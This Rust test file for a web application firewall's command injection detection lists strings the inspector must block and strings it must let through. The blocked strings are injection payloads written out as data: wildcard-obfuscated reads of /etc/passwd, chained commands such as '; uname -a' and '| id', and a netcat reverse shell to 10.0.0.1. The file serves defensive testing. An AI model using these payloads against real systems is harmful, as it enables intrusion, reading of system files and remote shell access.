//! Command injection: wildcard evasions, a command chained at a value's start,
//! commands run through another.

use pattern_guard_waf::Inspector;

use crate::harness::*;

/// Red-team harness, rotating scenario: shell wildcards in place of the letters of a
/// command (`/u?r/b?n/i?` runs `/usr/bin/id`) or a file (`/e*c/pa*wd`). Only in command
/// position; question marks in prose and URLs, and globs that list files, stay clean.
#[test]
fn shell_wildcard_evasions() {
    let w = Inspector::new();
    let form = |v: &str| {
        w.inspect_value("body:host", v, true)
            .map_or(0.0, |f| f.score)
    };
    for attack in [
        "127.0.0.1`/u?r/b?n/i?`",
        "127.0.0.1%60%2Fu%3Fr%2Fb%3Fn%2Fi%3F%60",
        "127.0.0.1;/???/??t /???/p??s??",
        "/bin/c?t /e*c/pa*wd",
        "127.0.0.1|/b?n/c?t /e?c/p?s?w?",
        "$(/u?r/b?n/wh?am?)",
        "127.0.0.1;/???/??t${IFS}/???/p??s??",
        "127.0.0.1\n/b[i]n/c[a-z]t /e[t]c/p[a]sswd",
    ] {
        assert!(form(attack) >= BLOCK, "{attack}");
    }
    for benign in [
        "Who is O'Brien? Where does he live?",
        "is the binary in /usr/bin?",
        "https://example.com/search?q=shoes&page=2",
        "/search?q=a+b&sort=price",
        "/target/\n*.log\n/build/*\n!/build/keep\n/**/node_modules\n/**/b*\n/bin/*",
        "rm -f /tmp/*.log",
        "cp src/*.rs /backup/",
        "Use `?` to match one character: `file?.txt` matches file1.txt",
        "Glob patterns like /usr/*/bin or ~/.config/**/*.toml are expanded by the shell.",
        "The pattern /var/log/*.[0-9] matches rotated logs; /tmp/??? matches three-letter names.",
        "/home/*/public_html",
    ] {
        assert!(form(benign) < BLOCK, "{benign}");
    }
}

/// CRS 932235 / 932340 (development data): a command chained at the very start of a
/// value (`;ps`, scored 5) is made to be appended to a command line. And a Markdown table
/// row whose column is named like a command (`| id | name |`) is no pipeline into `id`
/// (it was blocked); a row of real commands with arguments still scores high.
#[test]
fn a_value_that_starts_by_chaining_a_command() {
    let w = Inspector::new();
    for attack in [
        ";ps",
        ";perf --version",
        "&& id",
        "|| whoami",
        "; uname -a",
        "127.0.0.1 | id",
        "| id",
    ] {
        assert!(value_score(&w, attack) >= BLOCK, "{attack}");
    }
    for benign in [
        "| id | name | price |",
        ";) see you",
        "; this is a comment",
        "&& is a logical and",
        "O'Brien; ps: call me",
        "x;y",
    ] {
        assert!(value_score(&w, benign) < BLOCK, "{benign}");
    }
}

/// CRS 932230 / 932250 (development data): a dangerous command run through another one
/// (`time sh -c whoami`, `watch -n 1 sh -i`), scored 6; prose with the same words is not.
#[test]
fn wrapped_commands() {
    let w = Inspector::new();
    for attack in [
        "time sh -c whoami",
        "watch -n 1 sh -i",
        "nohup bash -i",
        "timeout 5s nc -e /bin/sh 10.0.0.1 4444",
        "sudo -u root bash -c id",
    ] {
        assert!(value_score(&w, attack) >= BLOCK, "{attack}");
    }
    for benign in [
        "time is money",
        "nice python tutorials for beginners",
        "watch the sh show",
        "Please time how long it takes",
        "sudo make me a sandwich",
        "exec summary for the board",
    ] {
        assert!(value_score(&w, benign) < BLOCK, "{benign}");
    }
}
